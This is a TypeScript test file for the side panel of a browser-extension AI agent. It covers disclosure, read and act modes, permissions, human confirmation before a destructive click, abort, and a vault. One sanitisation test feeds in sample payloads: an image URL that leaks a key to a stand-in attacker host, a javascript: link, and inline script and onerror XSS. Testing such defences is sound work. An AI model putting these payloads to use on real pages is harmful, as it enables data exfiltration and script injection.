import { render } from 'preact';
import { act } from 'preact/test-utils';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import type { Browser } from 'wxt/browser';
import { fakeBrowser } from 'wxt/testing/fake-browser';
import { App } from '../entrypoints/sidepanel/App';
import { SafeMarkdown } from '../entrypoints/sidepanel/components/SafeMarkdown';
import {
  DISCLOSURE_STORAGE_KEY,
  MOCK_SCRIPT_SESSION_KEY,
} from '../entrypoints/sidepanel/storage';
import { AgentOrchestrator } from '../src/agent/orchestrator';
import {
  AgentSessionStore,
  type SessionCheckpoint,
  type SessionIndexedDbAdapter,
} from '../src/agent/session-store';
import type {
  ActionReceipt,
  ActuatorCommand,
  BrowserDriver,
  PageSnapshot,
} from '../src/driver/types';
import { createLlmClient } from '../src/llm/client';
import { HostPermissionManager } from '../src/permissions/host-permissions';
import { VaultStore } from '../src/vault/vault-store';

function getByTestId(container: HTMLElement, testId: string): HTMLElement {
  const el = container.querySelector(`[data-testid="${testId}"]`);
  if (!el) {
    throw new Error(`Element with data-testid="${testId}" not found.`);
  }
  return el as HTMLElement;
}

function clickEl(el: HTMLElement): void {
  act(() => {
    el.click();
  });
}

function setInputValue(
  el: HTMLInputElement | HTMLTextAreaElement,
  value: string,
): void {
  act(() => {
    el.value = value;
    el.dispatchEvent(new Event('input', { bubbles: true }));
  });
}

function setSelectValue(el: HTMLSelectElement, value: string): void {
  act(() => {
    el.value = value;
    el.dispatchEvent(new Event('change', { bubbles: true }));
  });
}

function createMemoryIdb(): SessionIndexedDbAdapter {
  const map = new Map<string, SessionCheckpoint>();
  return {
    put: async (cp) => {
      map.set(cp.sessionId, structuredClone(cp));
    },
    get: async (id) => {
      const found = map.get(id);
      return found ? structuredClone(found) : null;
    },
    delete: async (id) => {
      map.delete(id);
    },
    getAll: async () =>
      Array.from(map.values()).map((cp) => structuredClone(cp)),
  };
}

function createFakeDriver(
  url = 'https://example.com/app',
  title = 'Example App',
): BrowserDriver {
  const attached = new Set<number>();
  return {
    name: 'fake-ui-driver',
    attachTab: async (tabId) => {
      attached.add(tabId);
    },
    detachTab: async (tabId) => {
      attached.delete(tabId);
    },
    getAttachedTabs: () => attached,
    readPage: async (tabId): Promise<PageSnapshot> => ({
      tabId,
      url,
      title,
      timestamp: Date.now(),
      frames: [
        {
          frameId: 0,
          parentFrameId: -1,
          url,
          title,
          origin: new URL(url).origin,
          viewport: {
            width: 1280,
            height: 720,
            scrollX: 0,
            scrollY: 0,
            devicePixelRatio: 1,
          },
          elements: [
            {
              ref: 'f0_e0',
              frameId: 0,
              tag: 'button',
              role: 'button',
              name: 'Delete Account',
              rect: { x: 10, y: 10, width: 120, height: 32 },
              recordFingerprint: 'fp-delete',
            },
            {
              ref: 'f0_e1',
              frameId: 0,
              tag: 'button',
              role: 'button',
              name: 'View Profile',
              rect: { x: 10, y: 60, width: 120, height: 32 },
              recordFingerprint: 'fp-profile',
            },
          ],
          tree: { role: 'document', name: title },
          sensitiveRects: [],
          scrollContainers: [],
          fileInputs: [],
          skippedHiddenCount: 0,
        },
      ],
      elements: [
        {
          ref: 'f0_e0',
          frameId: 0,
          tag: 'button',
          role: 'button',
          name: 'Delete Account',
          rect: { x: 10, y: 10, width: 120, height: 32 },
          recordFingerprint: 'fp-delete',
        },
        {
          ref: 'f0_e1',
          frameId: 0,
          tag: 'button',
          role: 'button',
          name: 'View Profile',
          rect: { x: 10, y: 60, width: 120, height: 32 },
          recordFingerprint: 'fp-profile',
        },
      ],
      sensitiveRects: [],
      skippedFrames: [],
      dialogEvents: [],
    }),
    actuate: async (_tabId, cmd: ActuatorCommand): Promise<ActionReceipt> => ({
      dispatched: true,
      effect: 'changed',
      postcondition: 'met',
      ref: 'ref' in cmd && cmd.ref ? cmd.ref : 'document',
      action: cmd.kind,
    }),
    navigate: async ({ url: nextUrl }) => ({ url: nextUrl, title }),
    manageTabs: async () => ({ tabs: [] }),
    captureView: async () => ({
      dataUrl: 'data:image/png;base64,iVBORw0KGgo=',
      mimeType: 'image/png',
      originalWidth: 100,
      originalHeight: 100,
      width: 100,
      height: 100,
      scale: 1,
      inverseScale: 1,
      maskedRectCount: 0,
    }),
    readDialogEvents: async () => [],
  };
}

function createMockTabsApi(initialTab: Browser.tabs.Tab) {
  const tabsById = new Map<number, Browser.tabs.Tab>();
  if (initialTab.id !== undefined) {
    tabsById.set(initialTab.id, initialTab);
  }
  const activatedListeners = new Set<
    (info: Browser.tabs.OnActivatedInfo) => void
  >();
  const updatedListeners = new Set<
    (
      tabId: number,
      changeInfo: Browser.tabs.OnUpdatedInfo,
      tab: Browser.tabs.Tab,
    ) => void
  >();
  const removedListeners = new Set<(tabId: number) => void>();

  return {
    tabsById,
    api: {
      get: async (id: number) => {
        const found = tabsById.get(id);
        if (!found) throw new Error(`Tab ${id} not found`);
        return found;
      },
      query: async () => Array.from(tabsById.values()),
      create: async (props: Browser.tabs.CreateProperties) => {
        const id = 99;
        const tab: Browser.tabs.Tab = {
          id,
          index: 1,
          windowId: 1,
          highlighted: true,
          active: props.active ?? true,
          pinned: false,
          incognito: false,
          url: props.url ?? 'about:blank',
          title: 'Created',
          frozen: false,
          selected: false,
          discarded: false,
          autoDiscardable: true,
          groupId: -1,
          lastAccessed: Date.now(),
        };
        tabsById.set(id, tab);
        return tab;
      },
      update: async (id: number, props: Browser.tabs.UpdateProperties) => {
        const existing = tabsById.get(id);
        if (!existing) return undefined;
        const next = { ...existing, ...props };
        tabsById.set(id, next);
        return next;
      },
      remove: async (id: number | number[]) => {
        const ids = Array.isArray(id) ? id : [id];
        for (const item of ids) {
          tabsById.delete(item);
        }
      },
      onActivated: {
        addListener: (cb: (info: Browser.tabs.OnActivatedInfo) => void) =>
          activatedListeners.add(cb),
        removeListener: (cb: (info: Browser.tabs.OnActivatedInfo) => void) =>
          activatedListeners.delete(cb),
      },
      onUpdated: {
        addListener: (
          cb: (
            tabId: number,
            changeInfo: Browser.tabs.OnUpdatedInfo,
            tab: Browser.tabs.Tab,
          ) => void,
        ) => updatedListeners.add(cb),
        removeListener: (
          cb: (
            tabId: number,
            changeInfo: Browser.tabs.OnUpdatedInfo,
            tab: Browser.tabs.Tab,
          ) => void,
        ) => updatedListeners.delete(cb),
      },
      onRemoved: {
        addListener: (cb: (tabId: number) => void) => removedListeners.add(cb),
        removeListener: (cb: (tabId: number) => void) =>
          removedListeners.delete(cb),
      },
    },
    triggerActivated(tabId: number, windowId = 1) {
      for (const cb of activatedListeners) {
        cb({ tabId, windowId });
      }
    },
    triggerUpdated(tab: Browser.tabs.Tab) {
      if (tab.id === undefined) return;
      tabsById.set(tab.id, tab);
      for (const cb of updatedListeners) {
        cb(tab.id, { url: tab.url, title: tab.title }, tab);
      }
    },
  };
}

function makeTab(overrides: Partial<Browser.tabs.Tab> = {}): Browser.tabs.Tab {
  return {
    id: 1,
    index: 0,
    windowId: 1,
    highlighted: true,
    active: true,
    pinned: false,
    incognito: false,
    url: 'https://example.com/dashboard',
    title: 'Example Dashboard',
    frozen: false,
    selected: false,
    discarded: false,
    autoDiscardable: true,
    groupId: -1,
    lastAccessed: Date.now(),
    ...overrides,
  };
}

describe('WS-7 Preact Side Panel UI', () => {
  let container: HTMLElement;

  beforeEach(() => {
    fakeBrowser.reset();
    document.body.innerHTML = '';
    container = document.createElement('div');
    document.body.appendChild(container);
    vi.restoreAllMocks();
  });

  afterEach(() => {
    render(null, container);
    vi.restoreAllMocks();
  });

  it('shows first-run Prominent Disclosure and persists acceptance to storage.local', async () => {
    const mockTabs = createMockTabsApi(makeTab());
    vi.spyOn(fakeBrowser.tabs, 'query').mockImplementation(mockTabs.api.query);
    vi.spyOn(fakeBrowser.tabs, 'get').mockImplementation(mockTabs.api.get);

    act(() => {
      render(<App />, container);
    });

    expect(getByTestId(container, 'prominent-disclosure')).toBeTruthy();
    expect(container.querySelector('h1')?.textContent).toBe(
      'BYOK Browser Agent (Alpha)',
    );

    clickEl(getByTestId(container, 'accept-disclosure-btn'));

    await vi.waitFor(() => {
      expect(getByTestId(container, 'mode-toggle')).toBeTruthy();
    });

    const stored = await fakeBrowser.storage.local.get(DISCLOSURE_STORAGE_KEY);
    expect(
      (stored[DISCLOSURE_STORAGE_KEY] as { accepted: boolean }).accepted,
    ).toBe(true);
  });

  it('defaults to Read mode, reacts to tabs.onActivated/onUpdated, and triggers site permission grant', async () => {
    const mockTabs = createMockTabsApi(makeTab({ id: 10 }));
    vi.spyOn(fakeBrowser.tabs, 'query').mockImplementation(mockTabs.api.query);
    vi.spyOn(fakeBrowser.tabs, 'get').mockImplementation(mockTabs.api.get);
    vi.spyOn(fakeBrowser.tabs.onActivated, 'addListener').mockImplementation(
      mockTabs.api.onActivated.addListener,
    );
    vi.spyOn(fakeBrowser.tabs.onActivated, 'removeListener').mockImplementation(
      mockTabs.api.onActivated.removeListener,
    );
    vi.spyOn(fakeBrowser.tabs.onUpdated, 'addListener').mockImplementation(
      mockTabs.api.onUpdated.addListener,
    );
    vi.spyOn(fakeBrowser.tabs.onUpdated, 'removeListener').mockImplementation(
      mockTabs.api.onUpdated.removeListener,
    );

    const containsSpy = vi.fn(async () => false);
    const requestSpy = vi.fn(async () => true);
    const fakeHostPerms = new HostPermissionManager({
      permissions: {
        contains: containsSpy,
        request: requestSpy,
        remove: async () => true,
        getAll: async () => ({ origins: [], permissions: [] }),
        onRemoved: { addListener: () => {}, removeListener: () => {} },
      },
      runtime: { getURL: () => 'chrome-extension://test/' },
    });

    act(() => {
      render(
        <App
          initialDisclosureAccepted={true}
          hostPermissions={fakeHostPerms}
        />,
        container,
      );
    });

    await vi.waitFor(() => {
      expect(getByTestId(container, 'active-tab-pill').textContent).toBe(
        'example.com',
      );
    });

    // INV-003: defaults to Read mode
    expect(
      getByTestId(container, 'mode-read-btn').getAttribute('aria-pressed'),
    ).toBe('true');
    expect(
      getByTestId(container, 'mode-act-btn').getAttribute('aria-pressed'),
    ).toBe('false');

    // Site permission request button
    clickEl(getByTestId(container, 'grant-site-access-btn'));
    await vi.waitFor(() => {
      expect(requestSpy).toHaveBeenCalledWith({
        origins: ['https://example.com/*'],
      });
      expect(getByTestId(container, 'site-access-granted')).toBeTruthy();
    });

    // React to tabs.onUpdated
    act(() => {
      mockTabs.triggerUpdated(
        makeTab({
          id: 10,
          url: 'https://docs.example.org/guide',
          incognito: true,
        }),
      );
    });
    await vi.waitFor(() => {
      expect(getByTestId(container, 'active-tab-pill').textContent).toBe(
        'docs.example.org',
      );
      expect(getByTestId(container, 'incognito-badge')).toBeTruthy();
    });

    // React to tabs.onActivated
    const tab2 = makeTab({
      id: 22,
      url: 'chrome://settings',
      title: 'Settings',
      incognito: false,
    });
    mockTabs.tabsById.set(22, tab2);
    act(() => {
      mockTabs.triggerActivated(22);
    });

    await vi.waitFor(() => {
      expect(getByTestId(container, 'active-tab-pill').textContent).toBe(
        'chrome://',
      );
      expect(getByTestId(container, 'restricted-surface-badge')).toBeTruthy();
    });
  });

  it('renders SafeMarkdown with zero innerHTML, zero remote images, and blocks javascript: URLs', () => {
    const malicious = [
      '# Heading',
      'Look at ![secret-leak](https://attacker.example/steal?k=123)',
      'Click [evil](javascript:alert(1)) or [safe](https://example.com/docs)',
      'Raw HTML <img src=x onerror=alert(1)> <script>alert(2)</script>',
      '```js',
      'const x = 1;',
      '```',
    ].join('\n');

    render(<SafeMarkdown text={malicious} />, container);

    expect(container.querySelectorAll('img')).toHaveLength(0);
    expect(container.querySelectorAll('script')).toHaveLength(0);
    expect(container.querySelectorAll('a[href^="javascript:"]')).toHaveLength(
      0,
    );
    expect(
      container.querySelector('[data-blocked-image="true"]')?.textContent,
    ).toContain('Remote image blocked: secret-leak');
    expect(
      container.querySelector('[data-blocked-link="true"]')?.textContent,
    ).toContain('evil (javascript:alert(1))');

    const safeAnchor = container.querySelector(
      'a[href="https://example.com/docs"]',
    );
    expect(safeAnchor?.getAttribute('rel')).toBe('noopener noreferrer');
    expect(container.textContent).toContain('<img src=x onerror=alert(1)>');
  });

  it('runs Mock provider, renders collapsible receipts, handles HITL confirmation/rejection, and supports Stop abort', async () => {
    const tab = makeTab({ id: 5, url: 'https://shop.example/account' });
    const mockTabs = createMockTabsApi(tab);
    vi.spyOn(fakeBrowser.tabs, 'query').mockImplementation(mockTabs.api.query);
    vi.spyOn(fakeBrowser.tabs, 'get').mockImplementation(mockTabs.api.get);

    const vaultStore = new VaultStore();
    const sessionStore = new AgentSessionStore({
      indexedDb: createMemoryIdb(),
    });
    const driver = createFakeDriver('https://shop.example/account', 'Account');
    const orchestrator = new AgentOrchestrator({
      driver,
      vaultStore,
      sessionStore,
      llmClient: createLlmClient(),
      tabs: mockTabs.api,
      dnr: {
        updateSessionRules: async () => {},
        getSessionRules: async () => [],
      },
    });

    await fakeBrowser.storage.local.set({
      byok_ui_settings_v1: {
        providerId: 'mock',
        model: 'mock-agent-v1',
        customBaseUrl: '',
        domainPolicy: {
          allowlist: [],
          blocklist: [],
          includeDefaultGuardlist: true,
          guardlistOverrides: [],
        },
        maxTurns: 10,
      },
    });

    await fakeBrowser.storage.session.set({
      [MOCK_SCRIPT_SESSION_KEY]: {
        turns: [
          {
            toolCalls: [{ id: 'tc1', name: 'read_page', arguments: {} }],
            finishReason: 'tool_calls',
          },
          {
            toolCalls: [
              { id: 'tc2', name: 'click', arguments: { ref: 'f0_e0' } },
            ],
            finishReason: 'tool_calls',
          },
          {
            text: 'Action was cancelled by user.',
            finishReason: 'stop',
          },
        ],
      },
    });

    act(() => {
      render(
        <App
          initialDisclosureAccepted={true}
          orchestrator={orchestrator}
          vaultStore={vaultStore}
          sessionStore={sessionStore}
        />,
        container,
      );
    });

    await vi.waitFor(() => {
      expect(getByTestId(container, 'active-tab-pill').textContent).toBe(
        'shop.example',
      );
    });

    // Switch to Act mode so click triggers HITL confirmation
    clickEl(getByTestId(container, 'mode-act-btn'));
    setInputValue(
      getByTestId(container, 'goal-input') as HTMLTextAreaElement,
      'Delete my account',
    );
    clickEl(getByTestId(container, 'run-goal-btn'));

    // HITL confirmation card should appear for Delete Account button
    await vi.waitFor(() => {
      const card = container.querySelector('[data-testid="hitl-card-confirm"]');
      if (!card) {
        throw new Error(
          `Missing hitl-card-confirm. Transcript: ${container.textContent}`,
        );
      }
      expect(getByTestId(container, 'hitl-target-meta').textContent).toContain(
        'Delete Account',
      );
    });

    // Reject the destructive click
    clickEl(getByTestId(container, 'hitl-reject-btn'));

    await vi.waitFor(() => {
      expect(getByTestId(container, 'assistant-message').textContent).toContain(
        'Action was cancelled by user.',
      );
    });

    // Expand collapsible read_page receipt
    const readReceipt = getByTestId(container, 'receipt-read_page');
    const toggleBtn = readReceipt.querySelector('button');
    expect(toggleBtn?.getAttribute('aria-expanded')).toBe('false');
    if (toggleBtn) clickEl(toggleBtn);
    await vi.waitFor(() => {
      expect(toggleBtn?.getAttribute('aria-expanded')).toBe('true');
      expect(readReceipt.textContent).toContain('elementCount');
    });

    // Verify Stop/Abort button interrupts an in-flight slow mock stream
    await fakeBrowser.storage.session.set({
      [MOCK_SCRIPT_SESSION_KEY]: {
        turns: [
          {
            textChunks: ['Part 1 ', 'Part 2 ', 'Part 3'],
            chunkDelayMs: 500,
            finishReason: 'stop',
          },
        ],
      },
    });

    setInputValue(
      getByTestId(container, 'goal-input') as HTMLTextAreaElement,
      'Stream slowly',
    );
    clickEl(getByTestId(container, 'run-goal-btn'));

    await vi.waitFor(() => {
      expect(getByTestId(container, 'stop-run-btn')).toBeTruthy();
    });
    clickEl(getByTestId(container, 'stop-run-btn'));

    await vi.waitFor(
      () => {
        const notice = container.querySelector('[data-testid="notice-warn"]');
        if (!notice) {
          throw new Error(
            `Missing notice-warn. Transcript: ${container.textContent}`,
          );
        }
        expect(notice.textContent).toContain('USER_ABORTED');
      },
      { timeout: 3000 },
    );
  });

  it('supports Settings Drawer Vault init/lock/unlock and Ollama Origin-strip helper', async () => {
    const mockTabs = createMockTabsApi(makeTab());
    vi.spyOn(fakeBrowser.tabs, 'query').mockImplementation(mockTabs.api.query);
    vi.spyOn(fakeBrowser.tabs, 'get').mockImplementation(mockTabs.api.get);

    const installRuleSpy = vi.fn(async () => ({
      applied: true,
      ruleId: 9001,
      urlFilter: '|http://localhost:11434/*',
      fallbackHint: 'OLLAMA_ORIGINS="chrome-extension://*,moz-extension://*"',
    }));
    const fakeHostPerms = new HostPermissionManager({
      permissions: {
        contains: async () => true,
        request: async () => true,
        remove: async () => true,
        getAll: async () => ({ origins: [], permissions: [] }),
        onRemoved: { addListener: () => {}, removeListener: () => {} },
      },
      runtime: { getURL: () => 'chrome-extension://test/' },
    });
    fakeHostPerms.installOllamaOriginStripRule = installRuleSpy;

    const vaultStore = new VaultStore();
    act(() => {
      render(
        <App
          initialDisclosureAccepted={true}
          vaultStore={vaultStore}
          hostPermissions={fakeHostPerms}
        />,
        container,
      );
    });

    clickEl(getByTestId(container, 'open-settings-btn'));
    await vi.waitFor(() => {
      expect(getByTestId(container, 'settings-drawer')).toBeTruthy();
    });

    // Switch provider to Ollama and test helper
    setSelectValue(
      getByTestId(container, 'provider-select') as HTMLSelectElement,
      'ollama',
    );
    await vi.waitFor(() => {
      expect(getByTestId(container, 'ollama-helper')).toBeTruthy();
    });
    clickEl(getByTestId(container, 'install-ollama-dnr-btn'));
    await vi.waitFor(() => {
      expect(installRuleSpy).toHaveBeenCalled();
    });

    // Initialize Vault, lock it, then unlock it
    setInputValue(
      getByTestId(container, 'vault-passphrase-input') as HTMLInputElement,
      'correct-horse-battery',
    );
    setInputValue(
      getByTestId(container, 'vault-passphrase-confirm') as HTMLInputElement,
      'correct-horse-battery',
    );
    clickEl(getByTestId(container, 'vault-init-btn'));

    await vi.waitFor(() => {
      expect(getByTestId(container, 'vault-lock-btn')).toBeTruthy();
    });

    clickEl(getByTestId(container, 'vault-lock-btn'));
    await vi.waitFor(() => {
      expect(getByTestId(container, 'vault-unlock-btn')).toBeTruthy();
    });

    setInputValue(
      getByTestId(container, 'vault-unlock-input') as HTMLInputElement,
      'correct-horse-battery',
    );
    clickEl(getByTestId(container, 'vault-unlock-btn'));
    await vi.waitFor(() => {
      expect(getByTestId(container, 'vault-lock-btn')).toBeTruthy();
    });
  });
});
